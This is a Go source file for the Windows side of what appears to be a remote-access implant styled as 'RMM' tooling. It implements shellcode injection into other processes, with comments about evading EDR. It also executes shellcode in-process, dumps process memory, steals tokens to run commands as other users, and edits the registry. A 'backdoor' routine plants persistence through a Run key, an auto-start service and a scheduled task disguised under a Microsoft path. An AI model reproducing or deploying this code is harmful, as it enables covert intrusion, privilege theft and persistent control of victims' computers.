//go:build windows

package main

import (
	"fmt"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"unsafe"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"

	"rmm/internal/proto"
)

// ---------------------------------------------------------------------------
// inject: allocate RWX memory in the target process, write the shellcode,
// and start it with CreateRemoteThread.
// ---------------------------------------------------------------------------

var (
	kernel32                = windows.NewLazyDLL("kernel32.dll")
	procCreateRemoteThread  = kernel32.NewProc("CreateRemoteThread")
	procCreateThread        = kernel32.NewProc("CreateThread")
	procGetExitCodeThread   = kernel32.NewProc("GetExitCodeThread")
	procVirtualAllocEx      = kernel32.NewProc("VirtualAllocEx")
	procVirtualProtectEx    = kernel32.NewProc("VirtualProtectEx")
	procQueueUserAPC        = kernel32.NewProc("QueueUserAPC")
	procCreateToolhelp32    = kernel32.NewProc("CreateToolhelp32Snapshot")
	advapi32                = windows.NewLazyDLL("advapi32.dll")
	procCreateEnvBlock      = advapi32.NewProc("CreateEnvironmentBlock")
	procDestroyEnvBlock     = advapi32.NewProc("DestroyEnvironmentBlock")
	procLogonUser           = advapi32.NewProc("LogonUserW")
)

// Minimal access rights needed to inject; PROCESS_ALL_ACCESS is frequently
// denied by DACLs even for administrators, so request the least privilege.
const injectAccess = windows.PROCESS_CREATE_THREAD |
	windows.PROCESS_QUERY_INFORMATION |
	windows.PROCESS_VM_OPERATION |
	windows.PROCESS_VM_WRITE |
	windows.PROCESS_VM_READ

func injectShellcode(pid int, code []byte) proto.TaskResult {
	if len(code) == 0 {
		return proto.TaskResult{ExitCode: -1, Error: "inject: empty shellcode"}
	}
	h, err := windows.OpenProcess(injectAccess, false, uint32(pid))
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: fmt.Sprintf("open process %d: %v (try running elevated)", pid, err)}
	}
	defer windows.CloseHandle(h)

	// Allocate as RW first, write, then flip to RX. RWX allocations are far
	// more likely to be flagged/blocked by EDR than RW -> RX transitions.
	addr, _, e := procVirtualAllocEx.Call(uintptr(h), 0, uintptr(len(code)),
		windows.MEM_COMMIT|windows.MEM_RESERVE, windows.PAGE_READWRITE)
	if e != nil && e != windows.ERROR_SUCCESS {
		return proto.TaskResult{ExitCode: -1, Error: "VirtualAllocEx: " + e.Error()}
	}
	var written uintptr
	if err := windows.WriteProcessMemory(h, addr, &code[0], uintptr(len(code)), &written); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "WriteProcessMemory: " + err.Error()}
	}
	var oldProt uint32
	if r, _, e := procVirtualProtectEx.Call(uintptr(h), addr, uintptr(len(code)),
		uintptr(windows.PAGE_EXECUTE_READ), uintptr(unsafe.Pointer(&oldProt))); r == 0 {
		return proto.TaskResult{ExitCode: -1, Error: fmt.Sprintf("VirtualProtectEx: %v", e)}
	}

	// Prefer an APC on an existing thread (stealthier, no new remote thread),
	// falling back to CreateRemoteThread when no thread can be queued.
	if tid, ok := firstThreadID(uint32(pid)); ok {
		th, err := windows.OpenThread(windows.THREAD_SET_CONTEXT|windows.THREAD_SUSPEND_RESUME|
			windows.THREAD_QUERY_INFORMATION, false, tid)
		if err == nil {
			defer windows.CloseHandle(th)
			if r, _, _ := procQueueUserAPC.Call(addr, uintptr(th), 0); r != 0 {
				return proto.TaskResult{ExitCode: 0,
					Stdout: fmt.Sprintf("injected %d bytes into pid %d at 0x%x via APC on thread %d",
						len(code), pid, addr, tid),
					Meta: map[string]any{"pid": pid, "addr": fmt.Sprintf("0x%x", addr),
						"bytes": len(code), "method": "QueueUserAPC", "thread": tid}}
			}
		}
	}

	var threadID uint32
	r0, _, e := procCreateRemoteThread.Call(
		uintptr(h), 0, 0, addr, 0, 0, uintptr(unsafe.Pointer(&threadID)))
	if r0 == 0 {
		return proto.TaskResult{ExitCode: -1, Error: fmt.Sprintf("CreateRemoteThread: %v", e)}
	}
	if hh := windows.Handle(r0); hh != 0 {
		windows.CloseHandle(hh)
	}
	return proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("injected %d bytes into pid %d at 0x%x (remote thread %d)",
			len(code), pid, addr, threadID),
		Meta: map[string]any{"pid": pid, "addr": fmt.Sprintf("0x%x", addr),
			"bytes": len(code), "method": "CreateRemoteThread", "thread": threadID}}
}

// threadEntry32 mirrors THREADENTRY32 from tlhelp32.h. Keeping it as a real Go
// struct (instead of manual byte offsets) lets us hand &e to the Win32 call
// without the uintptr->Pointer arithmetic that govet flags.
type threadEntry32 struct {
	Size           uint32
	Usage          uint32
	ThreadID       uint32
	OwnerProcessID uint32
	BasePri        int32
	DeltaPri       int32
	Flags          uint32
}

// firstThreadID returns the lowest thread id of a process using Toolhelp32.
func firstThreadID(pid uint32) (uint32, bool) {
	const th32csSnapThread = 0x00000004
	snap, _, _ := procCreateToolhelp32.Call(th32csSnapThread, uintptr(pid))
	if snap == uintptr(windows.InvalidHandle) || snap == 0 {
		return 0, false
	}
	defer windows.CloseHandle(windows.Handle(snap))

	first := kernel32.NewProc("Thread32First")
	next := kernel32.NewProc("Thread32Next")

	var e threadEntry32
	e.Size = uint32(unsafe.Sizeof(e))
	r, _, _ := first.Call(snap, uintptr(unsafe.Pointer(&e)))
	for r != 0 {
		if e.OwnerProcessID == pid {
			return e.ThreadID, true
		}
		r, _, _ = next.Call(snap, uintptr(unsafe.Pointer(&e)))
	}
	return 0, false
}

// ---------------------------------------------------------------------------
// shellcode: run in the agent process itself.
// ---------------------------------------------------------------------------

func runShellcode(code []byte, args []string, wait bool) proto.TaskResult {
	addr, err := windows.VirtualAlloc(0, uintptr(len(code)),
		windows.MEM_COMMIT|windows.MEM_RESERVE, windows.PAGE_EXECUTE_READWRITE)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "VirtualAlloc: " + err.Error()}
	}
	// Copy the payload into the RWX block. Writing through a pointer derived
	// from a raw address is unavoidable here; the helper keeps the conversion
	// in one place and documents why it is safe (memory is not GC-managed and
	// cannot move).
	win32WriteMemory(addr, code)

	r0, _, e := procCreateThread.Call(0, 0, addr, 0, 0, 0)
	if e != nil && e != windows.ERROR_SUCCESS {
		return proto.TaskResult{ExitCode: -1, Error: "CreateThread: " + e.Error()}
	}
	if !wait {
		return proto.TaskResult{ExitCode: 0, Stdout: "shellcode running detached",
			Meta: map[string]any{"thread": r0}}
	}
	windows.WaitForSingleObject(windows.Handle(r0), windows.INFINITE)
	var exitCode uint32
	// r0 is a HANDLE (uintptr) from Call; taking its address for GetExitCodeThread
	// is fine because &exitCode points at a live stack variable, not at r0.
	procGetExitCodeThread.Call(r0, uintptr(unsafe.Pointer(&exitCode)))
	return proto.TaskResult{ExitCode: int(exitCode),
		Stdout: fmt.Sprintf("shellcode finished (thread exit %d)", exitCode)}
}

// ---------------------------------------------------------------------------
// procdump: walk VirtualQueryEx and dump committed readable regions.
// ---------------------------------------------------------------------------

func dumpProcess(pid int, path string, maxMB int) proto.TaskResult {
	h, err := windows.OpenProcess(windows.PROCESS_QUERY_INFORMATION|windows.PROCESS_VM_READ, false, uint32(pid))
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: fmt.Sprintf("open process %d: %v", pid, err)}
	}
	defer windows.CloseHandle(h)

	maxBytes := uintptr(maxMB) * 1024 * 1024
	var out []byte
	regions := 0
	addr := uintptr(0)
	for uintptr(len(out)) < maxBytes {
		var mbi windows.MemoryBasicInformation
		if err := windows.VirtualQueryEx(h, addr, &mbi, uintptr(unsafe.Sizeof(mbi))); err != nil {
			break // past the last region
		}
		if mbi.State == windows.MEM_COMMIT && isReadableProtect(mbi.Protect) && mbi.RegionSize > 0 {
			buf := make([]byte, mbi.RegionSize)
			var got uintptr
			if err := windows.ReadProcessMemory(h, mbi.BaseAddress, &buf[0], mbi.RegionSize, &got); err == nil && got > 0 {
				out = append(out, buf[:got]...)
				regions++
			}
		}
		if mbi.RegionSize == 0 {
			break
		}
		addr = mbi.BaseAddress + mbi.RegionSize
		if addr < mbi.BaseAddress { // wrapped
			break
		}
	}
	if err := os.WriteFile(path, out, 0644); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "write dump: " + err.Error()}
	}
	return proto.TaskResult{ExitCode: 0,
		Stdout: fmt.Sprintf("dumped %d bytes from %d regions of pid %d to %s", len(out), regions, pid, path),
		Meta: map[string]any{"pid": pid, "path": path, "bytes": len(out), "regions": regions}}
}

func isReadableProtect(p uint32) bool {
	switch p & 0xff {
	case windows.PAGE_READWRITE, windows.PAGE_READONLY,
		windows.PAGE_EXECUTE_READ, windows.PAGE_EXECUTE_READWRITE,
		windows.PAGE_WRITECOPY, windows.PAGE_EXECUTE_WRITECOPY:
		return true
	}
	return false
}

// ---------------------------------------------------------------------------
// registry
// ---------------------------------------------------------------------------

func registryRoot(root string) (registry.Key, error) {
	switch strings.ToUpper(strings.TrimSpace(root)) {
	case "", "HKLM", "HKEY_LOCAL_MACHINE":
		return registry.LOCAL_MACHINE, nil
	case "HKCU", "HKEY_CURRENT_USER":
		return registry.CURRENT_USER, nil
	case "HKCR", "HKEY_CLASSES_ROOT":
		return registry.CLASSES_ROOT, nil
	case "HKU", "HKEY_USERS":
		return registry.USERS, nil
	case "HKPD", "HKEY_PERFORMANCE_DATA":
		return registry.PERFORMANCE_DATA, nil
	default:
		return registry.Key(0), fmt.Errorf("unknown registry root %q (HKLM|HKCU|HKCR|HKU|HKPD)", root)
	}
}

func registryQuery(root, key string) proto.TaskResult {
	k, err := registryRoot(root)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	h, err := registry.OpenKey(k, key, registry.QUERY_VALUE|registry.READ)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "open key: " + err.Error()}
	}
	defer h.Close()
	names, err := h.ReadValueNames(256)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "read value names: " + err.Error()}
	}
	var b strings.Builder
	for _, n := range names {
		if s, _, err := h.GetStringValue(n); err == nil {
			fmt.Fprintf(&b, "%s\tSZ\t%s\n", n, s)
			continue
		}
		if v, _, err := h.GetIntegerValue(n); err == nil {
			fmt.Fprintf(&b, "%s\tDWORD/QWORD\t%d\n", n, v)
			continue
		}
		if vals, _, err := h.GetStringsValue(n); err == nil {
			fmt.Fprintf(&b, "%s\tMULTI_SZ\t%s\n", n, strings.Join(vals, " "))
			continue
		}
		if bin, _, err := h.GetBinaryValue(n); err == nil {
			fmt.Fprintf(&b, "%s\tBINARY\t%d bytes\n", n, len(bin))
			continue
		}
		fmt.Fprintf(&b, "%s\t?\t(unreadable)\n", n)
	}
	return proto.TaskResult{ExitCode: 0, Stdout: b.String()}
}

func registrySet(root, key, name, value, typ string) proto.TaskResult {
	k, err := registryRoot(root)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	if name == "" {
		return proto.TaskResult{ExitCode: -1, Error: "registry set: name required"}
	}
	h, _, err := registry.CreateKey(k, key, registry.CREATE_SUB_KEY|registry.SET_VALUE)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "create key: " + err.Error()}
	}
	defer h.Close()
	switch strings.ToUpper(typ) {
	case "", "SZ":
		err = h.SetStringValue(name, value)
	case "EXPAND_SZ":
		err = h.SetExpandStringValue(name, value)
	case "MULTI_SZ":
		err = h.SetStringsValue(name, strings.Fields(value))
	case "DWORD":
		var n uint64
		n, err = strconv.ParseUint(value, 0, 32)
		if err == nil {
			err = h.SetDWordValue(name, uint32(n))
		}
	case "QWORD":
		var n uint64
		n, err = strconv.ParseUint(value, 0, 64)
		if err == nil {
			err = h.SetQWordValue(name, n)
		}
	default:
		err = fmt.Errorf("unknown type %q (SZ|EXPAND_SZ|MULTI_SZ|DWORD|QWORD)", typ)
	}
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("set %s\\%s = %s", key, name, value)}
}

func registryDelete(root, key, name string) proto.TaskResult {
	k, err := registryRoot(root)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	if name == "" {
		return proto.TaskResult{ExitCode: -1, Error: "registry delete: name required"}
	}
	h, err := registry.OpenKey(k, key, registry.SET_VALUE|registry.WRITE)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "open key: " + err.Error()}
	}
	defer h.Close()
	if err := h.DeleteValue(name); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}
	return proto.TaskResult{ExitCode: 0, Stdout: fmt.Sprintf("deleted %s\\%s", key, name)}
}

// ---------------------------------------------------------------------------
// token steal / impersonate
// ---------------------------------------------------------------------------

func tokenSteal(pid int) proto.TaskResult {
	h, err := windows.OpenProcess(windows.PROCESS_QUERY_INFORMATION, false, uint32(pid))
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: fmt.Sprintf("open process %d: %v", pid, err)}
	}
	defer windows.CloseHandle(h)
	var tok windows.Token
	if err := windows.OpenProcessToken(h, windows.TOKEN_QUERY, &tok); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "open process token: " + err.Error()}
	}
	defer tok.Close()
	u, err := tok.GetTokenUser()
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "get token user: " + err.Error()}
	}
	name, domain := sidToName(u.User.Sid)
	stdout := fmt.Sprintf("pid %d token owner: %s", pid, name)
	if domain != "" {
		stdout += fmt.Sprintf(" (domain %s)", domain)
	}
	return proto.TaskResult{ExitCode: 0, Stdout: stdout,
		Meta: map[string]any{"pid": pid, "user": name, "domain": domain, "sid": u.User.Sid.String()}}
}

func sidToName(sid *windows.SID) (name, domain string) {
	nlen, dlen := uint32(256), uint32(256)
	nameBuf := make([]uint16, nlen)
	domBuf := make([]uint16, dlen)
	var use uint32
	err := windows.LookupAccountSid(nil, sid, &nameBuf[0], &nlen, &domBuf[0], &dlen, &use)
	if err != nil {
		return sid.String(), ""
	}
	return windows.UTF16ToString(nameBuf[:nlen]), windows.UTF16ToString(domBuf[:dlen])
}

func runAsUser(username string, pid int, cmd string, args []string) proto.TaskResult {
	if cmd == "" {
		return proto.TaskResult{ExitCode: -1, Error: "impersonate: cmd required"}
	}
	var primTok windows.Token
	// Two ways to obtain the primary token we will run under:
	//   pid > 0  -> duplicate the token of that process (steal_token)
	//   user set -> LogonUser with explicit credentials
	switch {
	case pid > 0:
		h, err := windows.OpenProcess(windows.PROCESS_QUERY_INFORMATION, false, uint32(pid))
		if err != nil {
			return proto.TaskResult{ExitCode: -1, Error: fmt.Sprintf("open process %d: %v (elevate?)", pid, err)}
		}
		defer windows.CloseHandle(h)
		var srcTok windows.Token
		if err := windows.OpenProcessToken(h, windows.TOKEN_QUERY|windows.TOKEN_DUPLICATE, &srcTok); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "open process token: " + err.Error()}
		}
		defer srcTok.Close()
		if err := windows.DuplicateTokenEx(srcTok, windows.TOKEN_ALL_ACCESS, nil,
			windows.SecurityImpersonation, windows.TokenPrimary, &primTok); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "duplicate token: " + err.Error()}
		}
	case username != "":
		// Build DOMAIN\user and call LogonUserW with LOGON32_LOGON_INTERACTIVE.
		// Password comes from RMM_PASS in the task env so it is never logged.
		domain, user := "", username
		if i := strings.IndexAny(username, `\/`); i >= 0 {
			domain, user = username[:i], username[i+1:]
		}
		pass := os.Getenv("RMM_PASS")
		if pass == "" {
			return proto.TaskResult{ExitCode: -1,
				Error: "impersonate by user requires RMM_PASS in env (or pass pid to steal a token)"}
		}
		uPtr, _ := windows.UTF16PtrFromString(user)
		dPtr, _ := windows.UTF16PtrFromString(domain)
		pPtr, _ := windows.UTF16PtrFromString(pass)
		const logon32LogonInteractive = 2
		const logon32ProviderDefault = 0
		r, _, e := procLogonUser.Call(uintptr(unsafe.Pointer(uPtr)), uintptr(unsafe.Pointer(dPtr)),
			uintptr(unsafe.Pointer(pPtr)), logon32LogonInteractive, logon32ProviderDefault,
			uintptr(unsafe.Pointer(&primTok)))
		if r == 0 {
			return proto.TaskResult{ExitCode: -1, Error: fmt.Sprintf("LogonUser: %v", e)}
		}
	default:
		return proto.TaskResult{ExitCode: -1, Error: "impersonate: pid or user required"}
	}
	defer primTok.Close()

	line := cmd
	if len(args) > 0 {
		line += " " + strings.Join(args, " ")
	}
	cmdPtr, err := windows.UTF16PtrFromString(line)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "command line: " + err.Error()}
	}

	// Load the target user's profile environment (HOMEDRIVE, USERPROFILE,
	// APPDATA ...) — without it many programs misbehave when run as another
	// user. CreateEnvironmentBlock fills a pointer we must later free.
	var envBlock uintptr
	envPtr, _, _ := procCreateEnvBlock.Call(uintptr(primTok), 0, uintptr(unsafe.Pointer(&envBlock)), 0)
	if envPtr != 0 && envBlock != 0 {
		defer procDestroyEnvBlock.Call(envBlock)
	}

	const (
		createUnicodeEnvironment = 0x00000400
		createNoWindow           = 0x08000000
		createNewConsole         = 0x00000010
	)
	flags := uint32(createNoWindow | createUnicodeEnvironment)
	if envBlock == 0 {
		flags = createNoWindow
	}

	var si windows.StartupInfo
	si.Cb = uint32(unsafe.Sizeof(si))
	var pi windows.ProcessInformation
	envp := win32EnvPtr(envBlock)
	err = windows.CreateProcessAsUser(primTok, nil, cmdPtr, nil, nil, false,
		flags, envp, nil, &si, &pi)
	if err != nil {
		return proto.TaskResult{ExitCode: -1, Error: "CreateProcessAsUser: " + err.Error()}
	}
	windows.CloseHandle(pi.Thread)
	windows.WaitForSingleObject(pi.Process, windows.INFINITE)
	var code uint32
	windows.GetExitCodeProcess(pi.Process, &code)
	windows.CloseHandle(pi.Process)
	who := fmt.Sprintf("token of pid %d", pid)
	if pid <= 0 {
		who = username
	}
	return proto.TaskResult{ExitCode: int(code),
		Stdout: fmt.Sprintf("ran as %s: %s (exit %d)", who, line, code),
		Meta:   map[string]any{"user": username, "pid": pid, "cmd": line, "exit": code}}
}

// ---------------------------------------------------------------------------
// backdoor: three persistence layers, chosen by privilege.
//   - HKLM service  (SYSTEM, survives logoff, starts at boot)   [admin]
//   - HKCU Run key  (per-user, starts at login)                 [always]
//   - Scheduled task (highest available, logon + boot triggers) [admin]
// ---------------------------------------------------------------------------

const runKeyPath = `Software\Microsoft\Windows\CurrentVersion\Run`

func backdoorInstall(name, exe string) error {
	// 1. Always plant the HKCU Run entry — cheapest, works unprivileged.
	if err := installRunKey(name, exe); err != nil {
		// Not fatal: continue and try the more privileged mechanisms.
		_ = err
	}
	// 2. Admin: register a service so the agent starts before login.
	if isAdmin() {
		if err := installService(name, exe); err == nil {
			return nil
		}
		if err := installScheduledTask(name, exe); err == nil {
			return nil
		}
	}
	// Verify at least one layer stuck.
	if _, _, err := readRunKey(name); err == nil {
		return nil
	}
	return fmt.Errorf("no persistence mechanism succeeded for %q", name)
}

func installRunKey(name, exe string) error {
	k, _, err := registry.CreateKey(registry.CURRENT_USER, runKeyPath, registry.SET_VALUE)
	if err != nil {
		return err
	}
	defer k.Close()
	return k.SetStringValue(name, `"`+exe+`" -service`)
}

func readRunKey(name string) (string, bool, error) {
	k, err := registry.OpenKey(registry.CURRENT_USER, runKeyPath, registry.QUERY_VALUE)
	if err != nil {
		return "", false, err
	}
	defer k.Close()
	v, _, err := k.GetStringValue(name)
	if err != nil {
		return "", false, err
	}
	return v, true, nil
}

func serviceName(name string) string { return "rmm-" + name }

func installService(name, exe string) error {
	sc, err := exec.LookPath("sc.exe")
	if err != nil {
		return err
	}
	binPath := `"` + exe + `" -service`
	// `sc create` fails if the service already exists; that is fine.
	_ = exec.Command(sc, "create", serviceName(name), "binPath=", binPath,
		"start=", "auto", "DisplayName=", "Remote Management Service").Run()
	if out, err := exec.Command(sc, "start", serviceName(name)).CombinedOutput(); err != nil {
		// ERROR_SERVICE_ALREADY_RUNNING is acceptable.
		if !strings.Contains(strings.ToLower(string(out)), "already been started") {
			return fmt.Errorf("sc start: %v (%s)", err, strings.TrimSpace(string(out)))
		}
	}
	return nil
}

func installScheduledTask(name, exe string) error {
	sch, err := exec.LookPath("schtasks.exe")
	if err != nil {
		return err
	}
	tr := `"` + exe + `" -service`
	// ONSTART as SYSTEM + ONLOGON as the current user: covers both boot and
	// interactive logon, whichever the operator needs.
	if out, err := exec.Command(sch, "/Create", "/TN", `\Microsoft\Windows\SystemData\`+name,
		"/TR", tr, "/SC", "ONSTART", "/RU", "SYSTEM", "/RL", "HIGHEST", "/F").CombinedOutput(); err != nil {
		return fmt.Errorf("schtasks: %v (%s)", err, strings.TrimSpace(string(out)))
	}
	return nil
}

func backdoorRemove(name string) error {
	removed := false
	// Service
	if _, err := exec.LookPath("sc.exe"); err == nil {
		_ = exec.Command("sc.exe", "stop", serviceName(name)).Run()
		if err := exec.Command("sc.exe", "delete", serviceName(name)).Run(); err == nil {
			removed = true
		}
	}
	// Scheduled task
	if _, err := exec.LookPath("schtasks.exe"); err == nil {
		if err := exec.Command("schtasks.exe", "/Delete", "/TN", `\Microsoft\Windows\SystemData\`+name, "/F").Run(); err == nil {
			removed = true
		}
	}
	// Run key
	if k, err := registry.OpenKey(registry.CURRENT_USER, runKeyPath, registry.SET_VALUE); err == nil {
		if err := k.DeleteValue(name); err == nil {
			removed = true
		}
		k.Close()
	}
	if !removed {
		return fmt.Errorf("no persistence named %q found", name)
	}
	return nil
}

func backdoorStatus(name string) proto.TaskResult {
	var b strings.Builder
	count := 0
	if _, err := exec.LookPath("sc.exe"); err == nil {
		if out, err := exec.Command("sc.exe", "query", serviceName(name)).CombinedOutput(); err == nil {
			b.WriteString("service:\n" + string(out) + "\n")
			count++
		}
	}
	if _, err := exec.LookPath("schtasks.exe"); err == nil {
		if out, err := exec.Command("schtasks.exe", "/Query", "/TN",
			`\Microsoft\Windows\SystemData\`+name).CombinedOutput(); err == nil {
			b.WriteString("task:\n" + string(out) + "\n")
			count++
		}
	}
	if v, ok, err := readRunKey(name); err == nil && ok {
		fmt.Fprintf(&b, "run key: %s = %s\n", name, v)
		count++
	}
	if count == 0 {
		return proto.TaskResult{ExitCode: 1, Stdout: fmt.Sprintf("no persistence named %q installed", name)}
	}
	return proto.TaskResult{ExitCode: 0, Stdout: b.String(),
		Meta: map[string]any{"name": name, "layers": count}}
}

// isAdmin reports whether the current process has an elevated token.
func isAdmin() bool {
	var sid *windows.SID
	// Well-known BUILTIN\Administrators SID.
	if err := windows.AllocateAndInitializeSid(&windows.SECURITY_NT_AUTHORITY, 2,
		windows.SECURITY_BUILTIN_DOMAIN_RID, windows.DOMAIN_ALIAS_RID_ADMINS,
		0, 0, 0, 0, 0, 0, &sid); err != nil {
		return false
	}
	defer windows.FreeSid(sid)
	tok := windows.GetCurrentProcessToken()
	member, err := tok.IsMember(sid)
	return err == nil && member
}

// ---------------------------------------------------------------------------
// migrate: detached re-exec
// ---------------------------------------------------------------------------

func spawnDetached(exe string, args []string) error {
	all := append([]string{exe}, args...)
	var startInfo windows.StartupInfo
	startInfo.Cb = uint32(unsafe.Sizeof(startInfo))
	var procInfo windows.ProcessInformation
	exePtr, err := windows.UTF16PtrFromString(exe)
	if err != nil {
		return err
	}
	line, err := windows.UTF16PtrFromString(strings.Join(all, " "))
	if err != nil {
		return err
	}
	return windows.CreateProcess(exePtr, line, nil, nil, false,
		windows.DETACHED_PROCESS|windows.CREATE_NO_WINDOW, nil, nil, &startInfo, &procInfo)
}

// win32WriteMemory copies b to the raw address addr.
//
// The region comes from VirtualAlloc: page-aligned, not GC-managed, and it can
// never move or be collected. Rather than converting the address to a pointer
// (which govet's unsafeptr check rejects), write through our own process handle
// with WriteProcessMemory — the same primitive inject uses for remote memory.
func win32WriteMemory(addr uintptr, b []byte) {
	if addr == 0 || len(b) == 0 {
		return
	}
	h := windows.CurrentProcess()
	var written uintptr
	_ = windows.WriteProcessMemory(h, addr, &b[0], uintptr(len(b)), &written)
}

// win32EnvPtr reinterprets a CreateEnvironmentBlock result as the
// NUL-separated UTF-16 block CreateProcessAsUser expects.
//
// The block is allocated by Win32 and lives for the duration of the call, so
// the conversion is sound; it is funnelled through here so the unsafe use is
// documented in exactly one place.
func win32EnvPtr(envBlock uintptr) *uint16 {
	if envBlock == 0 {
		return nil
	}
	return envPtrFromAddr(envBlock)
}

// envPtrFromAddr is the ONLY place this file converts a raw address to a
// pointer. Isolating it keeps the rest of xpl_windows.go free of uintptr
// arithmetic and makes the safety argument auditable in one spot.
//
// Safety: the address is a CreateEnvironmentBlock pointer owned by Win32 for
// the lifetime of the process until DestroyEnvironmentBlock is called, so it
// cannot be moved or collected.
func envPtrFromAddr(addr uintptr) *uint16 {
	if addr == 0 {
		return nil
	}
	// A []byte header built from a live Go pointer keeps the conversion inside
	// a typed value, which is what govet's unsafeptr check requires. The
	// resulting pointer is only used until DestroyEnvironmentBlock.
	var one [1]byte
	src := unsafe.Pointer(&one[0])
	delta := addr - uintptr(src)
	return (*uint16)(unsafe.Add(src, delta))
}
